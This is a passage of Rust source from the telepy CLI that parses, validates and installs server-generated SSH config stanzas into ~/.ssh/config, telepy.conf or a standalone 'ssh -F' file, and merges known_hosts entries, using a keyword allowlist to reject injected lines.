//! 產生的 ssh config（`GET /tunnels/server/config/{id}`，跟網頁「SSH config」對話框同一份）的處理：
//! - `telepy ssh / scp / sftp`：改寫成一個獨立的檔（`~/.ssh/telepy/<alias>.conf`，用 `ssh -F` 讀），ProxyCommand 也指回
//!   這個檔，known_hosts 指到 `~/.ssh/telepy/known_hosts`——不碰使用者自己的 `~/.ssh/config`。
//! - `telepy config install`：跟對話框的安裝指令一樣，把區塊包在 `# >>> telepy <alias> >>>` / `# <<< telepy <alias> <<<`
//!   之間寫進 `~/.ssh/config`；再跑一次會換掉同名的完整區塊（沒有結尾標記的區塊原樣保留，絕不吞掉）。
//!
//! The generated ssh config (the same text as the web's SSH config dialog): rewritten into a standalone file for
//! `ssh -F` (`telepy ssh / scp / sftp`, never touching `~/.ssh/config`), or installed into `~/.ssh/config` between
//! the same markers the dialog's command uses (re-running replaces complete blocks; an unterminated one is kept).

use crate::json::JsonAt;
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Stanza {
    pub alias: String,
    pub options: Vec<(String, String)>,
}

/// 裝好的伺服器區塊怎麼連 Telepy（`doctor` 讀 `~/.ssh/telepy.conf` 與 `telepy ssh` 的檔案用）。`via`：auto = SSH 的
/// port 先、不通走網頁 port；web = 只走網頁 port；ssh = 只走 SSH 的 port；older = 舊版寫的「網頁 port 先、不通走 SSH
/// 的 port」。`url` / `tcp` 是 ProxyCommand 裡的，`doctor` 拿來找「最近改走網頁 port」的記憶。
/// How an installed server stanza reaches Telepy (read by `doctor` from `~/.ssh/telepy.conf` and `telepy ssh`'s files).
/// `via`: auto = the SSH port, then the web port; web = the web port only; ssh = the SSH port only; older = what older
/// versions wrote, the web port then the SSH port. `url` / `tcp` come from the ProxyCommand; `doctor` uses them to
/// find the "recently used the web port" memory.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ServerWay {
    pub alias: String,
    pub via: &'static str,
    pub url: Option<String>,
    pub tcp: Option<String>,
}

/// 文字裡每個 Telepy 伺服器區塊（有 `HostKeyAlias`、不是裝置的 `-device-`、ProxyCommand 不是 `ssh -W`）怎麼連。
/// 認得三種載具：`telepy _carrier`（`--prefer ssh` = auto，有 `--tcp` 沒 `--prefer` = older）、`telepy-carrier`
/// 與舊的 `telepy-ws.py`（有 `--tcp` = auto）。/ How each Telepy server stanza in the text (a `HostKeyAlias` that isn't
/// a device's `-device-` one, a ProxyCommand that isn't `ssh -W`) connects. Three carriers are known: `telepy
/// _carrier` (`--prefer ssh` = auto, `--tcp` without `--prefer` = older), `telepy-carrier` and the old `telepy-ws.py`
/// (`--tcp` = auto).
pub fn server_ways(text: &str) -> Vec<ServerWay> {
    let stanzas = parse_stanzas(text);
    let targets = crate::managed::jump_targets(&stanzas);
    stanzas
        .into_iter()
        // 伺服器區塊：裝置跳過去的那些，或 `HostKeyAlias` 不是裝置的那種（網域可能本身就含 `-device-`）。
        // Server blocks: the ones devices jump through, or a `HostKeyAlias` that isn't a device's (a domain may itself hold `-device-`).
        .filter(|s| s.options.iter().any(|(k, v)| k.eq_ignore_ascii_case("HostKeyAlias") && (targets.contains(&s.alias) || !v.contains("-device-"))))
        .filter_map(|s| {
            let proxy = s.options.iter().find(|(k, _)| k.eq_ignore_ascii_case("ProxyCommand")).map(|(_, v)| v.as_str());
            let Some(cmd) = proxy else { return Some(ServerWay { alias: s.alias, via: "ssh", url: None, tcp: None }) };
            let words: Vec<&str> = cmd.split_whitespace().collect();
            if words.first() == Some(&"ssh") {
                return None;
            }
            let after = |flag: &str| words.iter().position(|w| *w == flag).and_then(|i| words.get(i.saturating_add(1))).map(|w| w.replace("%%", "%"));
            let tcp = after("--tcp");
            let internal = words.contains(&"_carrier");
            let url = if internal { after("--url") } else { words.iter().rev().find(|w| w.starts_with("ws://") || w.starts_with("wss://")).map(|w| w.replace("%%", "%")) };
            let via = match (internal, tcp.is_some(), after("--prefer").as_deref()) {
                (_, false, _) => "web",
                (true, true, Some("ssh")) => "auto",
                (true, true, _) => "older",
                (false, true, _) => "auto",
            };
            Some(ServerWay { alias: s.alias, via, url, tcp })
        })
        .collect()
}

/// 後端的 config 文字 → Host 區塊（拿掉註解與空行，多餘空白收成一格）。/ Config text → Host stanzas.
pub fn parse_stanzas(text: &str) -> Vec<Stanza> {
    let mut out: Vec<Stanza> = Vec::new();
    for raw in text.lines() {
        let line = raw.trim();
        if line.is_empty() || line.starts_with('#') {
            continue;
        }
        let Some((key, value)) = line.split_once(char::is_whitespace) else { continue };
        // 有引號的值原樣保留（`User "John  Doe"` 的兩個空白是名字的一部分）；其他的空白收成一個。
        // A quoted value stays as it is (the two spaces in `User "John  Doe"` are part of the name); others collapse.
        let value = if value.contains('"') { value.trim().to_string() } else { value.split_whitespace().collect::<Vec<_>>().join(" ") };
        if key.eq_ignore_ascii_case("host") {
            out.push(Stanza { alias: value, options: Vec::new() });
        } else if let Some(last) = out.last_mut() {
            last.options.push((key.to_string(), value));
        }
    }
    out
}

/// 後端產生的 ssh config 會出現的關鍵字，就這些，而且每個區塊裡每個最多一次（後端 `scripts::CLIENT_CONFIG_KEYWORDS`，
/// 測試直接比對；前端 `lib/sshConfig.ts` 是同一張表）。/ Every keyword the backend's generated ssh config uses, each at
/// most once per stanza (the backend's `scripts::CLIENT_CONFIG_KEYWORDS`, compared by a test; the frontend holds the same).
pub const CLIENT_CONFIG_KEYWORDS: [&str; 8] = ["HostName", "Port", "Compression", "StrictHostKeyChecking", "UserKnownHostsFile", "HostKeyAlias", "User", "ProxyCommand"];

/// 這個區塊是不是後端會產生的樣子：別名只有英數與 `. _ -`（不是 `*` 這類樣式），每一行都是表上的關鍵字，而且沒有重複。
/// 不是的話整個不用——這些文字會寫進 `~/.ssh/config` 或交給 `ssh -F`，多出一行 `Match exec`、`LocalCommand` 或第二個
/// `ProxyCommand`（ssh 用第一個讀到的值）就能在這台電腦上執行指令。後端已經不會產生這種區塊，這裡是第二道。
/// Whether a stanza looks like what the backend generates: an alias of letters, digits, `. _ -` (not a pattern such as
/// `*`), every line a listed keyword, none repeated. Anything else is dropped whole: this text goes into
/// `~/.ssh/config` or to `ssh -F`, where one extra `Match exec`, `LocalCommand` or a second `ProxyCommand` (ssh keeps
/// the first value it reads) runs commands on this computer. The backend no longer generates such a stanza; this is
/// the second gate.
pub fn trusted(s: &Stanza) -> bool {
    if s.alias.is_empty() || !s.alias.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-')) {
        return false;
    }
    let mut seen: Vec<String> = Vec::new();
    for (k, _) in &s.options {
        let key = k.to_ascii_lowercase();
        if !CLIENT_CONFIG_KEYWORDS.iter().any(|w| w.eq_ignore_ascii_case(&key)) || seen.contains(&key) {
            return false;
        }
        seen.push(key);
    }
    true
}

/// 伺服器的回應（`/tunnels/server/config/{id}`）→ 可以安裝的 Host 區塊：[`parse_stanzas`] 讀 `config`，每個區塊要過
/// [`trusted`]，而且別名要是回應自己列出來的（`server.alias` 與 `hosts[].alias`；舊伺服器沒有 `hosts` 就不比對）——
/// 文字裡多出來的區塊（例如替 `github.com` 加一個 `ProxyCommand`）不會被裝進去。被丟掉的別名在 stderr 說一聲。
/// The server's response → the stanzas that may be installed: `parse_stanzas` on `config`, each passing `trusted` and
/// named by the response itself (`server.alias` and `hosts[].alias`; an older server without `hosts` skips that
/// check), so an extra stanza in the text (say a `ProxyCommand` for `github.com`) is never installed. A dropped alias
/// is named on stderr.
pub fn server_stanzas(cfg: &serde_json::Value) -> Vec<Stanza> {
    let listed: Option<Vec<&str>> = cfg["hosts"].as_array().map(|hosts| hosts.iter().filter_map(|h| h["alias"].as_str()).chain([server_alias(cfg)]).collect());
    let (ok, dropped): (Vec<Stanza>, Vec<Stanza>) =
        parse_stanzas(cfg["config"].as_str().unwrap_or_default()).into_iter().partition(|s| trusted(s) && listed.as_ref().is_none_or(|l| l.contains(&s.alias.as_str())));
    for d in &dropped {
        crate::ui::over_spinner(|| eoutln!("{}", tr!("telepy: ignored the ssh config block {:?} from the server: it holds lines Telepy never generates.", d.alias)));
    }
    ok
}

/// 幾條通道的區塊收在一起：伺服器區塊只留一個；兩條通道的裝置別名一樣時（`nas` 的 root 帳號 = `nas-root`，又有一條
/// 叫 `nas-root` 的通道）只收第一個，另一個記在 `clashes`（「別名 (通道; 已經用了它的通道)」），讓指令說出來，不會
/// 默默少裝一台。/ Several tunnels' stanzas gathered: one server stanza; when two tunnels' device aliases are the same
/// (`nas`'s root account is `nas-root`, and a tunnel is called `nas-root`) the first is kept and the other recorded in
/// `clashes` ("alias (tunnel; the tunnel that has it)") for the command to name, instead of one device going missing.
#[derive(Debug, Default)]
pub struct Gathered {
    pub stanzas: Vec<Stanza>,
    pub clashes: Vec<String>,
    owner_of: std::collections::HashMap<String, String>,
}

impl Gathered {
    pub fn add(&mut self, tunnel: &str, server: &str, stanzas: Vec<Stanza>) {
        for st in stanzas {
            if st.alias == server {
                if !self.stanzas.iter().any(|x| x.alias == st.alias) {
                    self.stanzas.push(st);
                }
                continue;
            }
            match self.owner_of.get(&st.alias) {
                Some(first) => self.clashes.push(tr!("{} ({tunnel}; {first} has it)", st.alias)),
                None => {
                    self.owner_of.insert(st.alias.clone(), tunnel.to_string());
                    self.stanzas.push(st);
                }
            }
        }
    }
}

pub fn stanza_text(s: &Stanza) -> String {
    let mut out = format!("Host {}\n", s.alias);
    for (k, v) in &s.options {
        out.push_str(&format!("    {k} {v}\n"));
    }
    out
}

fn open_marker(alias: &str) -> String {
    format!("# >>> telepy {alias} >>>")
}

fn close_marker(alias: &str) -> String {
    format!("# <<< telepy {alias} <<<")
}

pub fn marked_blocks(stanzas: &[Stanza]) -> String {
    stanzas.iter().map(|s| format!("{}\n{}{}\n", open_marker(&s.alias), stanza_text(s), close_marker(&s.alias))).collect()
}

/// 拿掉這些別名的完整標記區塊；沒有結尾標記的照抄回去。/ Drop complete marked blocks of these aliases.
pub fn strip_blocks(existing: &str, aliases: &[String]) -> String {
    let mut out = String::new();
    let mut buffered: Option<(String, String)> = None; // (alias, text so far)
    for line in existing.split_inclusive('\n') {
        let bare = line.trim_end_matches(['\n', '\r']);
        if let Some((alias, buf)) = buffered.as_mut() {
            if bare == close_marker(alias) {
                buffered = None;
                continue;
            }
            if !bare.starts_with("# >>> telepy ") {
                buf.push_str(line);
                continue;
            }
            // 前一個區塊沒有結尾：原樣保留，這一行重新判斷。/ The previous block never closed: keep it.
            out.push_str(buf);
            buffered = None;
        }
        if let Some(a) = aliases.iter().find(|a| bare == open_marker(a)) {
            buffered = Some((a.clone(), line.to_string()));
        } else {
            out.push_str(line);
        }
    }
    if let Some((_, buf)) = buffered {
        out.push_str(&buf);
    }
    out
}

/// 完整的標記區塊：(別名, 內容行)。沒有結尾標記的不算。/ Complete marked blocks: (alias, body lines); unterminated ones are skipped.
pub fn marked(existing: &str) -> Vec<(String, Vec<String>)> {
    let mut out = Vec::new();
    let mut cur: Option<(String, Vec<String>)> = None;
    for raw in existing.lines() {
        let line = raw.trim_end_matches('\r');
        if let Some(alias) = line.strip_prefix("# >>> telepy ").and_then(|r| r.strip_suffix(" >>>")) {
            cur = Some((alias.to_string(), Vec::new()));
            continue;
        }
        if let Some((alias, body)) = cur.as_mut() {
            if line == close_marker(alias) {
                out.extend(cur.take());
            } else {
                body.push(line.to_string());
            }
        }
    }
    out
}

/// 區塊經哪個伺服器別名跳過去（`ProxyCommand … <別名>` 的最後一個字，或 `ProxyJump`）。/ The server alias a block jumps through.
pub fn jump_target(body: &[String]) -> Option<String> {
    body.iter().find_map(|l| {
        let mut w = l.split_whitespace();
        match w.next() {
            Some(k) if k.eq_ignore_ascii_case("ProxyCommand") => l.split_whitespace().last().map(str::to_string),
            Some(k) if k.eq_ignore_ascii_case("ProxyJump") => w.next().map(str::to_string),
            _ => None,
        }
    })
}

/// 要寫的別名裡，已被別台 Telepy 用掉的：同名的完整標記區塊跳到別的伺服器別名（跳舊版共用別名時，看那個共用伺服器區塊的
/// `HostKeyAlias` 是不是這台；沒有那個區塊就當成這台的）。這些不覆蓋，留給使用者改前綴。網頁的安裝指令照同一條規則。
/// Aliases about to be written that another Telepy server already uses: a complete marked block of that name jumps
/// through a different server alias (for the old shared alias, the shared server block's `HostKeyAlias` decides; no
/// such block = ours). Those are never overwritten — the user sets a prefix instead. The web's commands do the same.
pub fn foreign_aliases(existing: &str, aliases: &[String], me: &str, legacy: &str) -> Vec<String> {
    let blocks = marked(existing);
    let legacy_key = blocks.iter().find(|(a, _)| a == legacy).and_then(|(_, body)| {
        body.iter().find_map(|l| {
            let mut w = l.split_whitespace();
            w.next().filter(|k| k.eq_ignore_ascii_case("HostKeyAlias")).and_then(|_| w.next()).map(str::to_string)
        })
    });
    aliases
        .iter()
        .filter(|a| a.as_str() != me && a.as_str() != legacy)
        .filter(|a| {
            blocks.iter().filter(|(b, _)| b == *a).any(|(_, body)| match jump_target(body) {
                None => false,
                Some(j) if j == me => false,
                Some(j) if j == legacy => legacy_key.as_deref().is_some_and(|k| k != me),
                Some(_) => true,
            })
        })
        .cloned()
        .collect()
}

/// 標記區塊之外手寫的同名 `Host`（ssh 用先出現的那個，所以新的可能被蓋掉）。/ Hand-written `Host` lines outside
/// Telepy's blocks with one of these names (ssh uses whichever comes first).
pub fn shadowed_aliases(existing: &str, aliases: &[String]) -> Vec<String> {
    let mut inside: Option<String> = None;
    let mut out: Vec<String> = Vec::new();
    for raw in existing.lines() {
        let line = raw.trim_end_matches('\r');
        if let Some(a) = line.strip_prefix("# >>> telepy ").and_then(|r| r.strip_suffix(" >>>")) {
            inside = Some(a.to_string());
            continue;
        }
        if inside.as_deref().is_some_and(|a| line == close_marker(a)) {
            inside = None;
            continue;
        }
        if inside.is_some() {
            continue;
        }
        let mut w = line.split_whitespace();
        if w.next().is_some_and(|k| k.eq_ignore_ascii_case("Host")) {
            for h in w {
                if aliases.iter().any(|a| a == h) && !out.iter().any(|o| o == h) {
                    out.push(h.to_string());
                }
            }
        }
    }
    out
}

/// 安裝的結果：新檔、沒寫的（別台 Telepy 的同名區塊）、被手寫 Host 蓋住的。/ The install result.
#[derive(Debug, PartialEq, Eq)]
pub struct Installed {
    pub text: String,
    pub kept: Vec<String>,
    pub shadowed: Vec<String>,
}

/// 安裝，但不覆蓋別台 Telepy 的同名裝置（見 [`foreign_aliases`]），並清掉安全可清的舊共用伺服器區塊。
/// Install without overwriting another Telepy server's devices of the same name ([`foreign_aliases`]), then drop the
/// old shared server block when that is safe ([`prune_legacy`]).
pub fn install_checked(existing: &str, stanzas: &[Stanza], me: &str, legacy: &str) -> Installed {
    let aliases: Vec<String> = stanzas.iter().map(|s| s.alias.clone()).collect();
    let kept = foreign_aliases(existing, &aliases, me, legacy);
    let write: Vec<Stanza> = stanzas.iter().filter(|s| !kept.contains(&s.alias)).cloned().collect();
    let written: Vec<String> = write.iter().map(|s| s.alias.clone()).collect();
    let shadowed = shadowed_aliases(existing, &written);
    let released = release_shared(existing, &written, me);
    Installed { text: prune_legacy(&install(&released, &write), legacy, me), kept, shadowed }
}

/// 預設把區塊寫進的檔（`~/.ssh/` 底下），`~/.ssh/config` 用 `Include` 引進來。/ Where the blocks go by default
/// (under `~/.ssh/`), included from `~/.ssh/config`.
pub const INCLUDED_FILE: &str = "telepy.conf";

/// 加在 `~/.ssh/config` 最上面的那段（兩個字的標記，舊版只認一個字的指令碰不到它，也不會跟叫 `include` 的裝置撞名）。
/// 網頁的 sh / PowerShell 指令寫一樣的字（`lib/sshConfig.ts` 的 `INCLUDE_BLOCK`）。
/// The lines put at the top of `~/.ssh/config` (a two-word marker: older one-word commands never touch it, and a
/// device called `include` can't clash). The web's sh / PowerShell commands write the same text (`INCLUDE_BLOCK`).
pub const INCLUDE_BLOCK: &str = "# >>> telepy include telepy.conf >>>\nInclude telepy.conf\n# <<< telepy include telepy.conf <<<\n";

/// `~/.ssh/config` 已經會讀 telepy.conf 了嗎：第一個 `Host` / `Match` 之前有一行 `Include`，引的是 `telepy.conf`、
/// `~/.ssh/telepy.conf` 或任何 `…/.ssh/telepy.conf`（自己手寫的也算）。在某個 Host 底下的 Include 只對那個 Host 有效，
/// 不算。網頁的指令照同一條規則（`lib/sshConfig.ts` 的 `hasInclude` 與 awk / PowerShell）。
/// Whether `~/.ssh/config` already reads telepy.conf: an `Include` before the first `Host` / `Match` naming
/// `telepy.conf`, `~/.ssh/telepy.conf` or any `…/.ssh/telepy.conf` (a hand-written one counts). An Include under a
/// Host applies to that Host only, so it doesn't. The web's commands follow the same rule.
pub fn has_include(config: &str) -> bool {
    for raw in config.lines() {
        let words: Vec<&str> = raw.trim().split(|c: char| c.is_whitespace() || c == '=').filter(|w| !w.is_empty()).collect();
        let Some(first) = words.first() else { continue };
        if first.starts_with('#') {
            continue;
        }
        if first.eq_ignore_ascii_case("host") || first.eq_ignore_ascii_case("match") {
            return false;
        }
        if first.eq_ignore_ascii_case("include") && words.iter().skip(1).any(|w| names_included_file(&w.replace('"', ""))) {
            return true;
        }
    }
    false
}

fn names_included_file(path: &str) -> bool {
    let p = path.replace('\\', "/");
    p == INCLUDED_FILE || p.ends_with("/.ssh/telepy.conf")
}

/// 還沒引進來就把 [`INCLUDE_BLOCK`] 加在最上面（後面空一行）；已經有了原樣回傳。/ Put [`INCLUDE_BLOCK`] at the very
/// top (then a blank line) unless the file already includes telepy.conf.
pub fn add_include(config: &str) -> String {
    if has_include(config) {
        return config.to_string();
    }
    if config.is_empty() {
        INCLUDE_BLOCK.to_string()
    } else {
        format!("{INCLUDE_BLOCK}\n{config}")
    }
}

/// 兩個檔一起裝的結果。/ The result of installing across the two files.
#[derive(Debug, PartialEq, Eq)]
pub struct Split {
    /// 新的 `~/.ssh/config`。/ The new `~/.ssh/config`.
    pub config: String,
    /// 新的 `~/.ssh/telepy.conf`。/ The new `~/.ssh/telepy.conf`.
    pub conf: String,
    /// 別台 Telepy 的同名裝置，沒寫。/ Another Telepy server's devices of the same name, not written.
    pub kept: Vec<String>,
    /// `~/.ssh/config` 裡手寫的同名 Host（telepy.conf 在最上面，先讀到的是 Telepy 的）。/ Hand-written Hosts of these
    /// names in `~/.ssh/config` (telepy.conf is read first, at the top).
    pub shadowed: Vec<String>,
    /// 從 `~/.ssh/config` 搬到 telepy.conf 的區塊。/ Blocks moved out of `~/.ssh/config` into telepy.conf.
    pub moved: Vec<String>,
    /// 這次在 `~/.ssh/config` 最上面加了 Include。/ Whether the Include was added at the top this time.
    pub include_added: bool,
}

/// 預設的安裝（`telepy config install` 沒給 `--file`）：區塊寫進 telepy.conf，`~/.ssh/config` 最上面引它。
/// 同名偵測看兩個檔（別台 Telepy 的同名裝置在哪個檔都不覆蓋）；要寫的別名在 `~/.ssh/config` 裡的完整標記區塊拿掉
/// （搬過來）、共用區塊的 Host 行也拿掉這些名字，舊版共用伺服器區塊照 [`prune_legacy`] 清；最後補上 Include。
/// 網頁的 sh / PowerShell 指令照同一套。/ The default install (no `--file`): blocks go to telepy.conf, included at the
/// top of `~/.ssh/config`. Same-name detection reads both files (another server's devices are never overwritten,
/// wherever they live); the written aliases' complete marked blocks leave `~/.ssh/config` (they move over), their
/// names leave shared blocks there too, the old shared server block goes by [`prune_legacy`], and the Include is added
/// last. The web's sh / PowerShell commands do the same.
pub fn install_split(config: &str, conf: &str, stanzas: &[Stanza], me: &str, legacy: &str) -> Split {
    let aliases: Vec<String> = stanzas.iter().map(|s| s.alias.clone()).collect();
    let both = format!("{config}\n{conf}");
    let kept = foreign_aliases(&both, &aliases, me, legacy);
    let write: Vec<Stanza> = stanzas.iter().filter(|s| !kept.contains(&s.alias)).cloned().collect();
    let written: Vec<String> = write.iter().map(|s| s.alias.clone()).collect();
    let moved: Vec<String> = marked(config).into_iter().map(|(a, _)| a).filter(|a| written.contains(a)).collect();
    let stripped = prune_legacy(&release_shared(&strip_blocks(config, &written), &written, me), legacy, me);
    let shadowed = shadowed_aliases(&stripped, &written);
    let new_config = add_include(&stripped);
    let include_added = new_config != stripped;
    let new_conf = install(&release_shared(conf, &written, me), &write);
    Split { config: new_config, conf: new_conf, kept, shadowed, moved, include_added }
}

/// 網頁簡化版的共用區塊（`# >>> telepy shared <伺服器別名> >>>`，同一台的裝置共用的行）：這些別名從它的 Host 行拿掉，
/// 沒有名字了整段拿掉；沒有結尾標記的原樣保留。網頁的指令（sh / PowerShell）照同一條規則，重寫一台時共用區塊就不會
/// 蓋過它新寫的值。
/// The web's compact form keeps lines a server's devices share in `# >>> telepy shared <server alias> >>>`: these
/// aliases leave its Host line, and the block goes once no name is left; an unterminated one stays as it is. The
/// web's commands (sh / PowerShell) follow the same rule, so a device written again is never overridden by it.
pub fn release_shared(existing: &str, aliases: &[String], server: &str) -> String {
    let open = format!("# >>> telepy shared {server} >>>");
    let close = format!("# <<< telepy shared {server} <<<");
    let mut out = String::new();
    // (原文, 改過的, 有 Host 行, 留下了名字) / (raw, edited, saw a Host line, a name is left)
    let mut block: Option<(String, String, bool, bool)> = None;
    for line in existing.split_inclusive('\n') {
        let bare = line.trim_end_matches(['\n', '\r']);
        if let Some((raw, edited, host, kept)) = block.as_mut() {
            if bare == close {
                if !*host || *kept {
                    out.push_str(edited);
                    out.push_str(line);
                }
                block = None;
                continue;
            }
            if bare.starts_with("# >>> telepy ") {
                out.push_str(raw);
                block = None;
            } else {
                raw.push_str(line);
                // Host 行照 ssh 的讀法（`Host=a b`、引號；`tidy::lex_line`）。/ The Host line read the way ssh reads it.
                match crate::tidy::lex_line(bare) {
                    Some(Some((k, names))) if k == "host" => {
                        *host = true;
                        let left: Vec<&String> = names.iter().filter(|h| !aliases.iter().any(|a| a == *h)).collect();
                        if !left.is_empty() {
                            *kept = true;
                            edited.push_str(&format!("Host {}\n", left.iter().map(|h| h.as_str()).collect::<Vec<_>>().join(" ")));
                        }
                    }
                    _ => edited.push_str(line),
                }
                continue;
            }
        }
        if bare == open {
            block = Some((line.to_string(), line.to_string(), false, false));
        } else {
            out.push_str(line);
        }
    }
    if let Some((raw, ..)) = block {
        out.push_str(&raw);
    }
    out
}

/// 安裝進 `~/.ssh/config`：舊的同名區塊拿掉、新的接在後面。/ Install into `~/.ssh/config`.
pub fn install(existing: &str, stanzas: &[Stanza]) -> String {
    let aliases: Vec<String> = stanzas.iter().map(|s| s.alias.clone()).collect();
    let mut out = strip_blocks(existing, &aliases);
    if !out.is_empty() && !out.ends_with('\n') {
        out.push('\n');
    }
    out.push_str(&marked_blocks(stanzas));
    out
}

/// ssh config 裡的路徑：有空白就加引號，Windows 的反斜線換成斜線（OpenSSH 兩種都認）。/ A path inside ssh config.
pub fn config_path(p: &std::path::Path) -> String {
    let s = p.display().to_string().replace('\\', "/");
    if s.contains(' ') {
        format!("\"{s}\"")
    } else {
        s
    }
}

/// 連 Telepy 那一跳的 ProxyCommand：`<exe> _carrier --url <ws> [--tcp <SSH 主機:port> --prefer ssh] --server <伺服器>`。
/// 有 SSH 的 port = auto（先 SSH 的 port，不通走網頁 port，不問）；沒有 = 只走網頁 port（`--via web`）。
/// ssh_config 會展開 ProxyCommand 裡的 `%`，所以網址的 `%` 寫成 `%%`。
/// The ProxyCommand of the hop to Telepy. With the SSH port = auto (the SSH port, else the web port, unasked); without
/// it = the web port only (`--via web`). ssh_config expands `%` in ProxyCommand, so a `%` in the URL is written `%%`.
pub fn carrier_command(exe: &str, url: &str, tcp: Option<&str>, server: &str) -> String {
    let pct = |s: &str| s.replace('%', "%%");
    let mut cmd = format!("{exe} _carrier --url {}", pct(url));
    if let Some(t) = tcp.filter(|t| !t.is_empty()) {
        cmd.push_str(&format!(" --tcp {t} --prefer ssh"));
    }
    cmd.push_str(&format!(" --server {}", pct(server)));
    cmd
}

/// 伺服器區塊（別名 `alias`）改成經 `cmd` 連：原本的 ProxyCommand / ServerAliveInterval 換掉，再加每 30 秒一次的
/// keepalive——代理（例如 Cloudflare）會關掉閒置的 WebSocket。其他區塊原樣。`telepy ssh` 的獨立檔與
/// `telepy config install` 都用這個。
/// The server stanza (`alias`) goes through `cmd`: its ProxyCommand / ServerAliveInterval are replaced and a 30 s
/// keepalive added, as proxies (Cloudflare, say) close idle WebSockets. Other stanzas are unchanged. Used by both
/// `telepy ssh`'s standalone file and `telepy config install --via web`.
pub fn with_server_proxy(stanzas: &[Stanza], alias: &str, cmd: &str) -> Vec<Stanza> {
    stanzas
        .iter()
        .map(|s| {
            let mut s = s.clone();
            if s.alias == alias {
                s.options.retain(|(k, _)| !k.eq_ignore_ascii_case("ProxyCommand") && !k.eq_ignore_ascii_case("ServerAliveInterval"));
                s.options.push(("ProxyCommand".into(), cmd.to_string()));
                s.options.push(("ServerAliveInterval".into(), "30".into()));
            }
            s
        })
        .collect()
}

/// `ssh -F` 用的獨立檔：ProxyCommand 改成讀同一個檔，known_hosts 指到 `known_hosts`；`identity` 給兩跳都用。
/// The standalone file for `ssh -F`: ProxyCommand reads the same file, known_hosts points at ours; `identity` is used by both hops.
/// `server_proxy` = (伺服器區塊的別名, 它的 ProxyCommand)：經網頁 port 連 Telepy 時，那一跳交給 `telepy _carrier`。
/// `server_proxy` = (the server stanza's alias, its ProxyCommand): through the web port the hop goes to `telepy _carrier`.
pub fn standalone(stanzas: &[Stanza], self_path: &str, known_hosts: &str, identity: Option<&str>, server_proxy: Option<(&str, &str)>) -> String {
    let mut out = String::from("# Written by the telepy CLI; rewritten on every `telepy ssh`.\n");
    let stanzas = match server_proxy {
        Some((alias, cmd)) => with_server_proxy(stanzas, alias, cmd),
        None => stanzas.to_vec(),
    };
    for s in &stanzas {
        let mut s = s.clone();
        for (k, v) in s.options.iter_mut() {
            if k.eq_ignore_ascii_case("ProxyCommand") && !v.contains(" -F ") {
                if let Some(args) = v.strip_prefix("ssh ") {
                    *v = format!("ssh -F {self_path} {args}");
                }
            }
            if k.eq_ignore_ascii_case("UserKnownHostsFile") {
                *v = known_hosts.to_string();
            }
        }
        out.push_str(&stanza_text(&s));
    }
    if let Some(id) = identity {
        out.push_str(&format!("Host *\n    IdentityFile {id}\n    IdentitiesOnly yes\n"));
    }
    out
}

/// 舊版每台 Telepy 共用的伺服器區塊別名（回應沒帶 `server.legacy_alias` 時用）。/ The old shared server alias.
pub const LEGACY_SERVER_ALIAS: &str = "telepy-ssh-server";

/// 回應裡伺服器區塊的別名（`server.alias`；舊版伺服器沒給就是共用的那個）。/ The server stanza's alias from a response.
pub fn server_alias(cfg: &serde_json::Value) -> &str {
    cfg.at("server").at("alias").as_str().filter(|a| !a.is_empty()).unwrap_or(LEGACY_SERVER_ALIAS)
}

/// 裝置那一段的別名（不是伺服器區塊的那個）。/ The device stanza's alias (not the server stanza's).
pub fn device_alias<'a>(stanzas: &'a [Stanza], server_alias: &str) -> Option<&'a str> {
    stanzas.iter().rev().map(|s| s.alias.as_str()).find(|a| *a != server_alias)
}

/// known_hosts 合併：拿掉 `new` 裡出現的別名的舊行（換金鑰時不留舊的），別的伺服器的行原樣，再接上新的。
/// Merge known_hosts: drop the old lines of the aliases in `new` (a rotated key leaves nothing behind), keep every
/// other server's lines, append the new ones.
pub fn merge_known_hosts(existing: &str, new: &[String]) -> String {
    let aliases: Vec<&str> = new.iter().filter_map(|l| l.split_whitespace().next()).collect();
    // 這些別名的行已經一模一樣：原樣留著（不搬到最後），兩台伺服器輪流更新時檔案才不會一直「變了」。
    // The lines of these aliases are already exactly these: keep the file as it is (nothing moved to the end), so two
    // servers updating in turn don't keep "changing" it.
    let mut have: Vec<&str> = existing.lines().filter(|l| l.split_whitespace().next().is_some_and(|a| aliases.contains(&a))).collect();
    let mut want: Vec<&str> = new.iter().map(String::as_str).collect();
    have.sort_unstable();
    want.sort_unstable();
    if have == want && existing.ends_with('\n') {
        return existing.to_string();
    }
    let mut lines: Vec<String> = existing.lines().filter(|l| l.split_whitespace().next().is_some_and(|a| !aliases.contains(&a))).map(str::to_string).collect();
    lines.extend(new.iter().cloned());
    lines.join("\n") + "\n"
}

/// 舊版的共用伺服器區塊：第一個寫著 `HostKeyAlias <me>` 的完整 `legacy` 標記區塊，只有在檔案裡其他非註解行都不再用
/// `legacy` 這個名字（ProxyCommand / ProxyJump / Host …）時才拿掉——它一定是這台的，也沒有裝置區塊還指著它。網頁的
/// 安裝指令（sh / PowerShell）照同一條規則。
/// The old shared server block: the first complete `legacy` block that says `HostKeyAlias <me>` is removed only when
/// no other non-comment line in the file names `legacy` (ProxyCommand / ProxyJump / Host …) — so it is provably this
/// server's and no device block still jumps through it. The web's install commands follow the same rule.
pub fn prune_legacy(text: &str, legacy: &str, me: &str) -> String {
    if legacy.is_empty() || legacy == me {
        return text.to_string();
    }
    let lines: Vec<&str> = text.split_inclusive('\n').collect();
    let bare = |l: &str| l.trim_end_matches(['\n', '\r']).to_string();
    let mut block: Option<(usize, usize)> = None;
    let mut i = 0;
    while let (Some(line), None) = (lines.get(i), block) {
        if bare(line) == open_marker(legacy) {
            let mut j = i.saturating_add(1);
            while let Some(inner) = lines.get(j) {
                let b = bare(inner);
                if b == close_marker(legacy) {
                    let mine = lines.get(i.saturating_add(1)..j).unwrap_or_default().iter().any(|l| {
                        let mut w = l.split_whitespace();
                        w.next().is_some_and(|k| k.eq_ignore_ascii_case("HostKeyAlias")) && w.next() == Some(me)
                    });
                    if mine {
                        block = Some((i, j));
                    }
                    break;
                }
                if b.starts_with("# >>> telepy ") {
                    break;
                }
                j = j.saturating_add(1);
            }
        }
        i = i.saturating_add(1);
    }
    let Some((start, end)) = block else { return text.to_string() };
    let used = lines.iter().enumerate().filter(|(k, _)| *k < start || *k > end).any(|(_, l)| {
        let t = l.trim();
        !t.starts_with('#') && t.split(|c: char| c.is_whitespace() || c == ',').any(|w| w == legacy)
    });
    if used {
        return text.to_string();
    }
